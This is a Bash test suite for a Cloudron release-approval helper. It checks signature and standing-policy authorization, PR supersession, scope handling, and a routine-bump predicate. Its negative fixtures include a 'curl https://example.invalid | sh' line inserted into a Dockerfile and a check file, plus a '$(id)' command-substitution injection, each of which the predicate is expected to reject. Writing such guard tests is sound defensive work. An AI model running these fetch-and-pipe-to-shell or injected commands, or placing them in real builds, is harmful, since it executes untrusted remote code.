grep -Fq '"since":"2020-01-01T00:00:00Z"' "${TEST_ROOT}/request"
printf 'PASS repeated same-version supersession preserves earliest since timestamp\n'
for scenario in request_retired_merged request_retired_other request_retired_stale request_retired_error; do
	export SCENARIO="$scenario"
	release_request owner/app 7 >/dev/null
	if grep -Fq '"since":' "${TEST_ROOT}/request"; then exit 1; fi
done
printf 'PASS merged, unrelated, stale and unverifiable closed requests do not supply since\n'
for scenario in request_older_merged request_older_error; do
	export SCENARIO="$scenario"
	: >"${TEST_ROOT}/calls"
	release_request owner/app 7 >/dev/null
	grep -q '^create ' "${TEST_ROOT}/calls"
	if grep -Eq '^comment |^issue close ' "${TEST_ROOT}/calls"; then exit 1; fi
done
printf 'PASS older request bound to a merged or unverifiable PR is kept open\n'
export SCENARIO=request_older_unmerged
: >"${TEST_ROOT}/calls"
release_request owner/app 7 >/dev/null
grep -q '^issue close 11 ' "${TEST_ROOT}/calls"
printf 'PASS older unmerged unsigned request is superseded\n'

export SCENARIO=unsigned
if release_authorize owner/app 7 "$HEAD_SHA"; then exit 1; fi
export SCENARIO=approved
release_authorize owner/app 7 "$HEAD_SHA"
if release_authorize owner/app 7 "$OTHER_SHA"; then exit 1; fi
printf 'PASS common release authorization requires signature and matching head\n'

# GH#37697: an unsigned request releases only through the signed standing
# policy; the predicate plumbing is exercised separately below.
(
	release_policy_authorizes() {
		printf 'policy-check %s %s %s\n' "$@" >>"${TEST_ROOT}/calls"
		case "$SCENARIO" in policy_denied | policy_changed | policy_inactive) return 1 ;; esac
		[[ "$1" == owner/app && "$2" == 7 && "$3" == "$HEAD_SHA" ]] || return 1
		printf '50\n'
		return 0
	}
	release_policy_active() {
		[[ "$SCENARIO" != policy_inactive ]] || return 1
		printf '50\t{}\n'
		return 0
	}
	run_case policy_unsigned 0 true true true
	grep -q 'authority: standing policy #50' "${TEST_ROOT}/calls"
	# Proven once to select the path and again immediately before merge.
	[[ "$(grep -c '^policy-check owner/app 7 ' "${TEST_ROOT}/calls")" -ge 2 ]]
	printf 'PASS policy: unsigned routine bump merges, publishes and records its authority\n'
	run_case policy_denied 0 false false false
	printf 'PASS policy: a non-routine change still waits for a per-release signature\n'
	run_case stale 0 false false false
	if grep -q '^policy-check ' "${TEST_ROOT}/calls"; then exit 1; fi
	run_case api_error 1 false false false
	if grep -q '^policy-check ' "${TEST_ROOT}/calls"; then exit 1; fi
	printf 'PASS policy: stale or unverifiable signatures never fall back to the policy\n'
	run_case policy_outsider_request 0 false false false
	if grep -q '^policy-check ' "${TEST_ROOT}/calls"; then exit 1; fi
	printf 'PASS policy: an outsider-authored request never reaches the policy\n'
	run_case policy_resumed 0 false true true
	grep -q 'authority: publication verification only; merge authority not recorded' "${TEST_ROOT}/calls"
	if grep -qi 'outside' "${TEST_ROOT}/calls"; then exit 1; fi
	if grep -q '^policy-check ' "${TEST_ROOT}/calls"; then exit 1; fi
	run_case policy_resumed_outsider_record 0 false true true
	grep -q 'authority: publication verification only; merge authority not recorded' "${TEST_ROOT}/calls"
	run_case policy_resumed_recorded 0 false true true
	grep -q "authority: standing policy #50 (merge recorded at ${HEAD_SHA}); publication verified" "${TEST_ROOT}/calls"
	if grep -qi 'outside' "${TEST_ROOT}/calls"; then exit 1; fi
	if grep -q '^policy-check ' "${TEST_ROOT}/calls"; then exit 1; fi
	printf 'PASS policy: a merged exact head reports a trusted recorded authority, else neutral wording, and never authorizes\n'
	run_case policy_changed 0 false true true
	grep -q 'issue close 12 --repo owner/app --reason not planned' "${TEST_ROOT}/calls"
	export SCENARIO=request_retired_moved
	release_request owner/app 7 >/dev/null
	grep -Fq '"since":"2020-01-01T00:00:00Z"' "${TEST_ROOT}/request"
	printf 'PASS policy: a fresh request inherits the retired moved-head request age\n'
	export SCENARIO=policy_inactive
	: >"${TEST_ROOT}/calls"
	pull_request_json() {
		jq -cn --arg head "$OTHER_SHA" '{head:{sha:$head,repo:{full_name:"owner/app"}},base:{ref:"main",repo:{full_name:"owner/app"}},state:"open",merged:false,draft:false,labels:[],auto_merge:null}'
		return 0
	}
	release_process true
	if grep -q 'issue close' "${TEST_ROOT}/calls"; then exit 1; fi
	printf 'PASS policy: without an active policy a moved unsigned request is left alone\n'
	unset -f pull_request_json
	export SCENARIO=policy_unsigned
	release_authorize owner/app 7 "$HEAD_SHA"
	if release_authorize owner/app 7 "$OTHER_SHA"; then exit 1; fi
	export SCENARIO=policy_denied
	if release_authorize owner/app 7 "$HEAD_SHA"; then exit 1; fi
	export SCENARIO=stale
	if release_authorize owner/app 7 "$HEAD_SHA"; then exit 1; fi
	export SCENARIO=policy_outsider_request
	if release_authorize owner/app 7 "$HEAD_SHA"; then exit 1; fi
	printf 'PASS policy: the merge-authority guard accepts only a policy-proven exact head from a trusted request\n'
)

# Exercise the real final transport-head guard, not just the merge stub.
SCRIPT_DIR="$SOURCE_DIR"
# shellcheck source=../full-loop-helper-merge.sh
source "${SOURCE_DIR}/full-loop-helper-merge.sh"
_merge_read_head_sha_with_admission_retry() {
	FULL_LOOP_MERGE_READ_HEAD_SHA="$OTHER_SHA"
	return 0
}
FULL_LOOP_EXPECTED_PR_HEAD_SHA="$HEAD_SHA"
FULL_LOOP_VERIFIED_PR_HEAD_SHA="$OTHER_SHA"
if _merge_resolve_match_head 7 owner/app; then
	printf 'FAIL unsigned head accepted during merge readiness\n'
	exit 1
fi
printf 'PASS changed head during readiness rejected by merge transport\n'

# The new routine's exact command and description remain discoverable.
# shellcheck source=../routines/core-routines.sh
source "${SOURCE_DIR}/routines/core-routines.sh"
get_core_routine_entries | grep -F 'r924|x|Cloudron releases — process signed approvals|repeat:cron(*/30 * * * *)' >/dev/null
describe_r924 linux | grep -F 'scripts/cloudron-release-approval-helper.sh process --apply' >/dev/null
printf 'PASS half-hour approval routine registered\n'

# Isolate selection from publication in the existing harness: no network or merge.
(
	# Routine helpers above define their own main; restore the CLI under test.
	# shellcheck source=../cloudron-release-approval-helper.sh
	source "${SOURCE_DIR}/cloudron-release-approval-helper.sh"
	REPOS_FILE="${TEST_ROOT}/repos.json"
	printf '%s\n' '{"initialized_repos":[{"slug":"owner/app","app_type":"cloudron-package"},{"slug":"owner/other","app_type":"cloudron-package"},{"slug":"owner/disabled","app_type":"cloudron-package","maintenance":false}]}' >"$REPOS_FILE"
	gh() {
		local command="$1" target="${2:-}"
		printf '%s\n' "$*" >>"${TEST_ROOT}/calls"
		[[ "$command" == api && ("$target" == repos/owner/app || "$target" == repos/owner/other) ]] || return 9
		[[ "${SCENARIO:-}" != scope_denied ]] || { printf 'false\n'; return 0; }
		printf 'true\n'
		return 0
	}
	release_issues() {
		local repo="$1"
		printf 'list %s\n' "$repo" >>"${TEST_ROOT}/calls"
		printf '[{"number":12},{"number":13}]\n'
		return 0
	}
	release_process_issue() {
		local repo="$1" issue="$2" apply="$3"
		printf '%s %s %s\n' "$repo" "$issue" "$apply"
		return 0
	}
	# Scope selection only; held-PR reconciliation is exercised separately below.
	release_reconcile_held() {
		return 0
	}
	release_retry_interrupted() {
		return 0
	}
	assert_scope() {
		local expected="$1"
		shift
		local output=""
		: >"${TEST_ROOT}/calls"
		output=$(main process "$@") || return 1
		[[ "$output" == "$expected" ]] || { printf 'FAIL scope: %s\n' "$output"; return 1; }
		printf 'PASS scope: process %s\n' "$*"
		return 0
	}
	assert_scope $'owner/app 12 false\nowner/app 13 false\nowner/other 12 false\nowner/other 13 false'
	assert_scope $'owner/app 12 true\nowner/app 13 true\nowner/other 12 true\nowner/other 13 true' --apply
	assert_scope $'owner/other 12 false\nowner/other 13 false' --repo owner/other
	if grep -q 'repos/owner/app\|list owner/app' "${TEST_ROOT}/calls"; then exit 1; fi
	assert_scope $'owner/app 12 false\nowner/other 12 false' --issue 12
	assert_scope 'owner/app 12 true' --repo owner/app --issue 12 --apply
	assert_scope 'owner/other 13 true' --apply --issue 13 --repo owner/other
	assert_scope '' --repo owner/app --issue 99
	for args in missing_repo missing_issue invalid_repo invalid_issue zero_issue duplicate_repo duplicate_issue unknown; do
		: >"${TEST_ROOT}/calls"
		case "$args" in
		missing_repo) set -- --apply --repo ;;
		missing_issue) set -- --apply --issue ;;
		invalid_repo) set -- --apply --repo invalid ;;
		invalid_issue) set -- --apply --issue nope ;;
		zero_issue) set -- --apply --issue 0 ;;
		duplicate_repo) set -- --repo owner/app --repo owner/other ;;
		duplicate_issue) set -- --issue 12 --issue 13 ;;
		unknown) set -- --apply --unknown ;;
		esac
		if main process "$@"; then exit 1; fi
		[[ ! -s "${TEST_ROOT}/calls" ]]
		printf 'PASS invalid scope rejected before processing: %s\n' "$args"
	done
	if main process --repo owner/unregistered --apply; then exit 1; fi
	if main process --repo owner/disabled --apply; then exit 1; fi
	export SCENARIO=scope_denied
	if main process --repo owner/app --issue 12 --apply; then exit 1; fi
	printf 'PASS scoped processing retains registration, maintenance and authority gates\n'
	# GH#39145: no registered package is a no-op; an unreadable registry still fails.
	unset SCENARIO
	printf '%s\n' '{"initialized_repos":[{"slug":"owner/plain"},{"slug":"owner/disabled","app_type":"cloudron-package","maintenance":false}]}' >"$REPOS_FILE"
	: >"${TEST_ROOT}/calls"
	main process --apply
	[[ ! -s "${TEST_ROOT}/calls" ]]
	printf '%s\n' '{}' >"$REPOS_FILE"
	if main process --apply; then exit 1; fi
	[[ ! -s "${TEST_ROOT}/calls" ]]
	printf 'PASS empty registry is a no-op; malformed registry still fails\n'
)

# GH#36268: held worker PRs get their deferred approval request, and older
# unsigned upstream bumps that main or the requested PR bundles are superseded.
# Worker PRs 20/21/22 link findings 30/31/32 (v1.0.0/v2.0.0/v3.0.0); main
# bundles 1.5.0. Human PR 25 and draft PR 26 are never candidates.
(
	# shellcheck source=../cloudron-release-approval-helper.sh
	source "${SOURCE_DIR}/cloudron-release-approval-helper.sh"
	held_request_body() {
		local pr="$1"
		jq -cn --argjson pr "$pr" --arg head "$HEAD_SHA" \
			'{schema:1,repository:"owner/app",pr:$pr,head:$head,version:"1.2.3",upstream:"3.0.0",owns_hold:true}'
		return 0
	}
	gh() {
		local command="$1" target="${2:-}" number="" version="" author=OWNER head=""
		printf 'gh %s\n' "$*" >>"${TEST_ROOT}/calls"
		case "$command $target" in
		'pr list')
			[[ "$HELD_SCENARIO" != list_error ]] || return 1
			# unmarked: PR 21 also links trusted, marker-less issue 37 ahead of finding 31.
			jq -cn --arg scenario "$HELD_SCENARIO" '[20,21,22] | map({number:., isDraft:false, isCrossRepository:false, headRefOid:("head-" + tostring),
				labels:[{name:"release-approval-required"},{name:"origin:worker"}], closingIssuesReferences:[{number:(. + 10)}]})
				| map(if $scenario == "unmarked" and .number == 21 then .closingIssuesReferences |= [{number:37}] + . else . end)
				+ [{number:25,isDraft:false,isCrossRepository:false,headRefOid:"head-25",labels:[{name:"release-approval-required"}],closingIssuesReferences:[{number:35}]},
				   {number:26,isDraft:true,isCrossRepository:false,headRefOid:"head-26",labels:[{name:"release-approval-required"},{name:"origin:worker"}],closingIssuesReferences:[{number:36}]}]'
			;;
		'api repos/owner/app/issues/37') printf '{"state":"open","author_association":"OWNER","body":"Related tracking issue"}\n' ;;
		'api repos/owner/app/issues/3'[0-2])
			number="${target##*/}"
			[[ "$HELD_SCENARIO" != finding_error || "$number" != 31 ]] || return 1
			case "$number" in 30) version=1.0.0 ;; 31) version=2.0.0 ;; *) version=3.0.0 ;; esac
			[[ "$HELD_SCENARIO" != untrusted || "$number" != 31 ]] || author=CONTRIBUTOR
			jq -cn --arg version "$version" --arg author "$author" \
				'{state:"open",author_association:$author,body:("Finding\n<!-- aidevops:cloudron-package-monitor upstream-v" + $version + " -->\n")}'
			;;
		'api repos/owner/app/contents/CloudronManifest.json?ref=main') printf '{"version":"1.2.3","upstreamVersion":"1.5.0"}\n' ;;
		'api repos/owner/app/pulls/'*)
			number="${target##*/}"
			head="head-${number}"
			[[ "$HELD_SCENARIO" != changed || "$number" != 21 ]] || head=moved
			jq -cn --arg head "$head" '{state:"open",merged:false,draft:false,author_association:"OWNER",
				head:{sha:$head,repo:{full_name:"owner/app"}},base:{repo:{full_name:"owner/app"}},
				labels:[{name:"release-approval-required"},{name:"origin:worker"}]}'
			;;
		'issue close') return 0 ;;
		*)
			printf 'Unexpected gh call: %s\n' "$*" >&2
			return 9
			;;
		esac
		return 0
	}
	release_checks() {
		[[ "$HELD_SCENARIO" != pending ]] || return 1
		printf '[]\n'
		return 0
	}
	release_request() {
		local repo="$1" pr="$2"
		printf 'request %s %s\n' "$repo" "$pr" >>"${TEST_ROOT}/calls"
		[[ "$HELD_SCENARIO" != request_error ]] || return 1
		[[ "$HELD_SCENARIO" != threads ]] || return 3
		touch "${TEST_ROOT}/requested"
		return 0
	}
	release_dispatch_thread_remediation() {
		printf 'remediate %s %s\n' "$1" "$2" >>"${TEST_ROOT}/calls"
		return 0
	}
	release_issues() {
		local out='[]'
		if [[ -f "${TEST_ROOT}/requested" || "$HELD_SCENARIO" == signed ]]; then
			out=$(jq -c --arg body "$(held_request_body 22)" '. + [{number:40,body:$body}]' <<<"$out")
		fi
		if [[ "$HELD_SCENARIO" == signed || "$HELD_SCENARIO" == unsigned_request ]]; then
			out=$(jq -c --arg body "$(held_request_body 21)" '. + [{number:41,body:$body}]' <<<"$out")
		fi
		printf '%s\n' "$out"
		return 0
	}
	release_verify() {
		local repo="$1" issue="$2"
		if [[ "$HELD_SCENARIO" == signed && "$issue" == 41 ]]; then
			printf 'VERIFIED\n'
			return 0
		fi
		printf 'NO_APPROVAL\n'
		return 1
	}
	release_comment() {
		local repo="$1" issue="$2"
		printf 'comment %s\n' "$issue" >>"${TEST_ROOT}/calls"
		return 0
	}
	gh_pr_close_safe() {
		printf 'pr-close %s\n' "$1" >>"${TEST_ROOT}/calls"
		return 0
	}
	gh_pr_comment() {
		cat >/dev/null
		printf 'pr-comment %s\n' "$1" >>"${TEST_ROOT}/calls"
		return 0
	}
	run_held() {
		local scenario="$1" apply="$2" expected_rc="$3" rc=0
		export HELD_SCENARIO="$scenario"
		rm -f "${TEST_ROOT}/requested"
		: >"${TEST_ROOT}/calls"
		release_reconcile_held owner/app "$apply" "$(release_issues owner/app)" >"${TEST_ROOT}/held-out" 2>&1 || rc=$?
		[[ "$rc" -eq "$expected_rc" ]] || {
			printf 'FAIL held %s rc=%s\n' "$scenario" "$rc"
			cat "${TEST_ROOT}/held-out"
			return 1
		}
		return 0
	}
	has_call() {
		grep -qx -- "$1" "${TEST_ROOT}/calls"
		return $?
	}
	no_call() {
		if grep -qx -- "$1" "${TEST_ROOT}/calls"; then
			printf 'FAIL held %s: unexpected call %s\n' "$HELD_SCENARIO" "$1"
			return 1
		fi
		return 0
	}
	line_of() {
		grep -nx -- "$1" "${TEST_ROOT}/calls" | cut -d: -f1
		return 0
	}

	run_held request true 0
	has_call 'request owner/app 22'
	no_call 'request owner/app 25'
	no_call 'request owner/app 26'
	# One assertion per line: set -e ignores failures on the left of &&.
	has_call 'pr-close 20'
	has_call 'pr-close 21'
	no_call 'pr-close 22'
	no_call 'pr-close 25'
	no_call 'pr-close 26'
	has_call 'gh issue close 30 --repo owner/app --reason not planned'
	has_call 'gh issue close 31 --repo owner/app --reason not planned'
	no_call 'gh issue close 32 --repo owner/app --reason not planned'
	has_call 'comment 30'
	has_call 'comment 31'
	has_call 'pr-comment 21'
	# Close before comment: an interrupted run never repeats a comment.
	[[ "$(line_of 'pr-close 21')" -lt "$(line_of 'pr-comment 21')" ]]
	[[ "$(line_of 'gh issue close 31 --repo owner/app --reason not planned')" -lt "$(line_of 'comment 31')" ]]
	grep -q 'main already bundles upstream 1.5.0' "${TEST_ROOT}/held-out"
	grep -q 'PR #22 bundles newer v3.0.0 (finding #32)' "${TEST_ROOT}/held-out"
	printf 'PASS held: newest worker PR requested; older bumps superseded by main or the request\n'

	run_held pending true 0
	no_call 'request owner/app 22'
	has_call 'pr-close 20'
	no_call 'pr-close 21'
	grep -q 'waits for terminal-green checks' "${TEST_ROOT}/held-out"
	printf 'PASS held: pending checks wait; only bumps main already bundles are superseded\n'

	# GH#36292: a failed request fails the run without blocking independent work.
	run_held request_error true 1
	has_call 'request owner/app 22'
	has_call 'pr-close 20'
	no_call 'pr-close 21'
	no_call 'gh issue close 31 --repo owner/app --reason not planned'
	printf 'PASS held: a failed request is counted; bumps main bundles are still superseded\n'

	# GH#39648: open review-bot threads are a wait, not a failure, and queue a response.
	run_held threads true 0
	has_call 'request owner/app 22'
	has_call 'remediate owner/app 22'
	has_call 'pr-close 20'
	no_call 'pr-close 21'
	grep -q 'waits for resolved review-bot threads' "${TEST_ROOT}/held-out"
	printf 'PASS held: open review-bot threads wait and queue a response before any request\n'

	run_held signed true 0
	no_call 'request owner/app 22'
	has_call 'pr-close 20'
	no_call 'pr-close 21'
	no_call 'gh issue close 41 --repo owner/app --reason not planned'
	no_call 'gh issue close 31 --repo owner/app --reason not planned'
	grep -q 'PR #21: retained; approval request #41 is VERIFIED' "${TEST_ROOT}/held-out"
	printf 'PASS held: a signed approval is never superseded\n'

	run_held unsigned_request true 0
	has_call 'request owner/app 22'
	has_call 'pr-close 21'
	has_call 'gh issue close 41 --repo owner/app --reason not planned'
	has_call 'comment 41'
	printf 'PASS held: an older unsigned request closes with its superseded PR\n'

	run_held dry false 0
	if grep -Eq '^(request |pr-close |pr-comment |comment )|^gh issue close' "${TEST_ROOT}/calls"; then exit 1; fi
	grep -q 'PR #22: would request release approval (dry run)' "${TEST_ROOT}/held-out"
	grep -q 'PR #20: would supersede' "${TEST_ROOT}/held-out"
	grep -q 'PR #21: would supersede' "${TEST_ROOT}/held-out"
	printf 'PASS held: dry run reports and never writes\n'

	run_held changed true 0
	has_call 'pr-close 20'
	no_call 'pr-close 21'
	no_call 'gh issue close 31 --repo owner/app --reason not planned'
	printf 'PASS held: a PR that changed after listing is retained\n'

	run_held untrusted true 0
	no_call 'pr-close 21'
	printf 'PASS held: an outsider-authored finding marker never authorizes supersession\n'

	run_held unmarked true 0
	has_call 'pr-close 21'
	has_call 'gh issue close 31 --repo owner/app --reason not planned'
	no_call 'gh issue close 37 --repo owner/app --reason not planned'
	printf 'PASS held: a trusted linked issue without a monitor marker is not a finding\n'

	for scenario in finding_error list_error; do
		run_held "$scenario" true 1
		if grep -Eq '^(request |pr-close |pr-comment |comment )|^gh issue close' "${TEST_ROOT}/calls"; then exit 1; fi
	done
	printf 'PASS held: API errors fail closed before any write\n'
)

# GH#37697: the routine-bump predicate. The fixture mirrors a real upstream-only
# bump (manifest, Dockerfile pin, changelogs and test assertions).
b64() {
	printf '%s' "$1" | base64 | tr -d '\n'
	return 0
}
# The policy is the helper's real default, so its insertion pattern is tested
# against realistic check-file lines.
POLICY_JSON=$(
	# shellcheck source=../cloudron-release-approval-helper.sh
	source "${SOURCE_DIR}/cloudron-release-approval-helper.sh"
	release_policy_metadata "$(release_policy_body owner/app 'Maintainer command: x')" owner/app
)
BASE_MANIFEST='{"id":"io.example.app","version":"0.1.43","upstreamVersion":"3.39.87","changelog":"file://CHANGELOG"}'
HEAD_MANIFEST='{"id":"io.example.app","version":"0.1.44","upstreamVersion":"3.39.114","changelog":"file://CHANGELOG"}'
BASE_DOCKERFILE=$'FROM base@sha256:abc\nARG NODE_VERSION=10.1.43\nARG AIDEVOPS_VERSION=3.39.87\n'
HEAD_DOCKERFILE=$'FROM base@sha256:abc\nARG NODE_VERSION=10.1.43\nARG AIDEVOPS_VERSION=3.39.114\n'
CHECK_PREFIX=$'main() {\n\tjq -e \'.version == "'
BASE_CHECK="${CHECK_PREFIX}"$'0.1.43" and .upstreamVersion == "3.39.87"\' m || return 1\n\tassert_contains CHANGELOG \'[0.1.43]\' || return 1\n\tassert_contains Dockerfile \'ARG AIDEVOPS_VERSION=3.39.87\' || return 1\n}\n'
CHECK_INSERTED=$'\tassert_contains CHANGELOG \'* Update the bundled aidevops CLI to 3.39.114.\' || return 1\n\tassert_contains CHANGELOG.md "- Updated and pinned the bundled aidevops CLI to \\`3.39.114\\`." || return 1\n'
HEAD_CHECK="${CHECK_PREFIX}"$'0.1.44" and .upstreamVersion == "3.39.114"\' m || return 1\n\tassert_contains CHANGELOG \'[0.1.44]\' || return 1\n'"${CHECK_INSERTED}"$'\tassert_contains Dockerfile \'ARG AIDEVOPS_VERSION=3.39.114\' || return 1\n}\n'
routine_doc() {
	local filter="${1:-.}"
	jq -cn --argjson policy "$POLICY_JSON" --arg bm "$(b64 "$BASE_MANIFEST")" --arg hm "$(b64 "$HEAD_MANIFEST")" \
		--arg bd "$(b64 "$BASE_DOCKERFILE")" --arg hd "$(b64 "$HEAD_DOCKERFILE")" \
		--arg bc "$(b64 "$BASE_CHECK")" --arg hc "$(b64 "$HEAD_CHECK")" '
		{policy: $policy, finding_upstream: "3.39.114",
		 files: [{filename: "CHANGELOG", status: "modified", additions: 3, deletions: 0},
		         {filename: "CHANGELOG.md", status: "modified", additions: 6, deletions: 0},
		         {filename: "CloudronManifest.json", status: "modified", additions: 2, deletions: 2},
		         {filename: "Dockerfile", status: "modified", additions: 2, deletions: 2},
		         {filename: "test/package-test.sh", status: "modified", additions: 6, deletions: 4}],
		 contents: {"CloudronManifest.json": {base: $bm, head: $hm}, Dockerfile: {base: $bd, head: $hd},
		            "test/package-test.sh": {base: $bc, head: $hc}}}
		| '"$filter"
	return 0
}
# Rejections must name the expected reason so a removed guard cannot pass
# silently through a different one.
assert_routine() {
	local expected="$1" label="$2" filter="${3:-.}" reason="${4:-}" output="" rc=0
	output=$(routine_doc "$filter" | python3 "${SOURCE_DIR}/cloudron_routine_bump.py" --repository owner/app) || rc=$?
	if [[ "$expected" == routine ]]; then
		[[ "$rc" -eq 0 && "$output" == ROUTINE_BUMP ]] || { printf 'FAIL routine %s: %s\n' "$label" "$output"; return 1; }
	else
		[[ -n "$reason" && "$rc" -eq 1 && "$output" == NOT_ROUTINE:*"$reason"* ]] || { printf 'FAIL not-routine %s rc=%s: %s\n' "$label" "$rc" "$output"; return 1; }
	fi
	printf 'PASS predicate %s: %s\n' "$label" "$output"
	return 0
}
manifest_head() {
	printf '.contents["CloudronManifest.json"].head = "%s"' "$(b64 "$1")"
	return 0
}
dockerfile_head() {
	printf '.contents.Dockerfile.head = "%s"' "$(b64 "$1")"
	return 0
}
check_head() {
	printf '.contents["test/package-test.sh"].head = "%s"' "$(b64 "$1")"
	return 0
}
manifest_base() {
	printf '.contents["CloudronManifest.json"].base = "%s"' "$(b64 "$1")"
	return 0
}
assert_routine routine 'upstream-only bump'
assert_routine routine 'without a pinned-file change' 'del(.files[3]) | del(.contents.Dockerfile)'
assert_routine routine 'check file with substitution only' "$(check_head "${HEAD_CHECK//"$CHECK_INSERTED"/}")"
assert_routine not 'extra file' '.files += [{filename: "start.sh", status: "modified", additions: 1, deletions: 0}]' 'outside the standing policy'
assert_routine not 'added check file' '.files[4].status = "added"' 'only in-place modifications'
assert_routine not 'renamed pinned file' '.files[3].previous_filename = "Dockerfile.old"' 'only in-place modifications'
assert_routine not 'manifest unchanged' 'del(.files[2])' 'the manifest must change'
assert_routine not 'no changelog entry' 'del(.files[0, 1])' 'a changelog entry is required'
assert_routine not 'changelog deletion' '.files[0].deletions = 1' 'changelog edits must only add lines'
assert_routine not 'too many files' '.files += [range(0; 20) | {filename: "CHANGELOG", status: "modified", additions: 1, deletions: 0}]' 'empty or too large'
assert_routine not 'other manifest field' "$(manifest_head '{"id":"io.example.other","version":"0.1.44","upstreamVersion":"3.39.114","changelog":"file://CHANGELOG"}')" 'manifest changes beyond'
assert_routine not 'added manifest field' "$(manifest_head '{"id":"io.example.app","version":"0.1.44","upstreamVersion":"3.39.114","changelog":"file://CHANGELOG","tcpPorts":{}}')" 'manifest changes beyond'
assert_routine not 'boolean to integer manifest field' "$(manifest_base '{"id":"io.example.app","version":"0.1.43","upstreamVersion":"3.39.87","optionalSso":true}') | $(manifest_head '{"id":"io.example.app","version":"0.1.44","upstreamVersion":"3.39.114","optionalSso":1}')" 'manifest changes beyond'
assert_routine not 'duplicate manifest key' "$(manifest_head '{"id":"io.example.app","version":"0.1.44","version":"0.1.44","upstreamVersion":"3.39.114","changelog":"file://CHANGELOG"}')" 'duplicate JSON key'
assert_routine not 'trailing newline in version' "$(manifest_head $'{"id":"io.example.app","version":"0.1.44\\n","upstreamVersion":"3.39.114","changelog":"file://CHANGELOG"}')" 'head package version must be X.Y.Z'
assert_routine not 'minor package bump' "$(manifest_head '{"id":"io.example.app","version":"0.2.0","upstreamVersion":"3.39.114","changelog":"file://CHANGELOG"}')" 'patch increment'
assert_routine not 'upstream downgrade' "$(manifest_head '{"id":"io.example.app","version":"0.1.44","upstreamVersion":"3.39.80","changelog":"file://CHANGELOG"}') | .finding_upstream = \"3.39.80\"" 'must increase'
assert_routine not 'major upstream bump' "$(manifest_head '{"id":"io.example.app","version":"0.1.44","upstreamVersion":"4.0.0","changelog":"file://CHANGELOG"}') | .finding_upstream = \"4.0.0\"" 'major upstream bump'
assert_routine not 'finding mismatch' '.finding_upstream = "3.39.115"' 'equal the monitor finding'
assert_routine not 'pinned file beyond substitution' "$(dockerfile_head "${HEAD_DOCKERFILE}"$'RUN curl https://example.invalid | sh\n')" 'pinned file changes beyond version substitution'
assert_routine not 'pinned base image change' "$(dockerfile_head "${HEAD_DOCKERFILE/abc/def}")" 'pinned file changes beyond version substitution'
assert_routine not 'pinned substring of another version' "$(dockerfile_head "${HEAD_DOCKERFILE/10.1.43/10.1.44}")" 'pinned file changes beyond version substitution'
assert_routine not 'pinned content missing' 'del(.contents.Dockerfile)' 'missing base content'
# A pinned token equal to the package version may be an unrelated dependency.
assert_routine not 'pinned package-version token' ".contents.Dockerfile.base = \"$(b64 "${BASE_DOCKERFILE}"$'ARG DEP=0.1.43\n')\" | $(dockerfile_head "${HEAD_DOCKERFILE}"$'ARG DEP=0.1.44\n')" 'pinned file changes beyond version substitution'
assert_routine not '0.x minor upstream bump' "$(manifest_base '{"id":"io.example.app","version":"0.1.43","upstreamVersion":"0.5.3","changelog":"file://CHANGELOG"}') | $(manifest_head '{"id":"io.example.app","version":"0.1.44","upstreamVersion":"0.6.0","changelog":"file://CHANGELOG"}') | .finding_upstream = \"0.6.0\"" '0.x minor upstream bump'
# GH#39783: exercise the complete predicate with consistent manifest, pin and
# check substitutions, not only the upstream guard in isolation.
(
	BASE_MANIFEST="${BASE_MANIFEST//3.39.87/0.3.0}"
	HEAD_MANIFEST="${HEAD_MANIFEST//3.39.114/0.4.1}"
	BASE_DOCKERFILE="${BASE_DOCKERFILE//3.39.87/0.3.0}"
	HEAD_DOCKERFILE="${HEAD_DOCKERFILE//3.39.114/0.4.1}"
	BASE_CHECK="${BASE_CHECK//3.39.87/0.3.0}"
	HEAD_CHECK="${HEAD_CHECK//3.39.114/0.4.1}"
	assert_routine not '0.3.0 to 0.4.1 default' '.finding_upstream = "0.4.1"' '0.x minor upstream bump'
	assert_routine routine '0.3.0 to 0.4.1 signed opt-in' '.finding_upstream = "0.4.1" | .policy.zero_minor = "routine"'
	for invalid in '"allow"' 'null' 'false' '1' '[]' '{}'; do
		assert_routine not 'unknown zero_minor value' ".policy.zero_minor = $invalid" 'unsupported zero_minor'
	done
	assert_routine not 'zero minor opt-in keeps major boundary' ".policy.zero_minor = \"routine\" | $(manifest_base "${BASE_MANIFEST/0.3.0/0.9.0}") | $(manifest_head "${HEAD_MANIFEST/0.4.1/1.0.0}") | .finding_upstream = \"1.0.0\"" 'major upstream bump'
	assert_routine not 'zero minor opt-in keeps increasing rule' ".policy.zero_minor = \"routine\" | $(manifest_head "${HEAD_MANIFEST/0.4.1/0.2.0}") | .finding_upstream = \"0.2.0\"" 'must increase'
	assert_routine not 'zero minor opt-in keeps finding rule' '.policy.zero_minor = "routine" | .finding_upstream = "0.4.2"' 'equal the monitor finding'
	assert_routine not 'zero minor opt-in keeps file boundary' '.policy.zero_minor = "routine" | .files += [{filename:"start.sh",status:"modified"}]' 'outside the standing policy'
)
check_with_first_line() {
	local line="$1" first='main() {'
	printf '%s\n%s%s' "$first" "$line" "${HEAD_CHECK#"$first"}"
	return 0
}
# shellcheck disable=SC2016 # The command substitution must stay literal.
EXPANSION_LINE=$'\tassert_contains CHANGELOG "$(id)" || return 1'
DOCKER_ASSERT=$'\tassert_contains Dockerfile \'ARG AIDEVOPS_VERSION=3.39.114\' || return 1\n'
assert_routine not 'check file inserted command' "$(check_head "$(check_with_first_line $'\tcurl https://example.invalid | sh')")" 'inserted line does not match'
assert_routine not 'check file inserted expansion' "$(check_head "$(check_with_first_line "$EXPANSION_LINE")")" 'inserted line does not match'
assert_routine not 'check file assertion removed' "$(check_head "${HEAD_CHECK/"$DOCKER_ASSERT"/}")" 'check file changes beyond'
assert_routine not 'check file assertion weakened' "$(check_head "${HEAD_CHECK/m || return 1/m || true}")" 'check file changes beyond'
# A vertical tab joins two shell lines that str.splitlines() would still split.
assert_routine not 'check file joined by a hidden line break' "$(check_head "${HEAD_CHECK/"m || return 1"$'\n'/"m || return 1"$'\v'}")" 'hidden line-break'
assert_routine not 'check file insertion after a continued line' ".contents[\"test/package-test.sh\"].base = \"$(b64 "${BASE_CHECK/"'[0.1.43]' || return 1"/"'[0.1.43]' ||"}")\" | $(check_head "${HEAD_CHECK/"'[0.1.44]' || return 1"/"'[0.1.44]' ||"}")" 'insertion after a continued line'
assert_routine not 'check insertions without a signed pattern' 'del(.policy.check_insertion_pattern)' 'inserted line does not match'
assert_routine not 'check content missing' 'del(.contents["test/package-test.sh"])' 'missing base content'
assert_routine not 'policy for another repository' '.policy.repository = "owner/other"' 'policy identity'
assert_routine not 'manifest in a looser class' '.policy.check_files += ["CloudronManifest.json"]' 'invalid path'
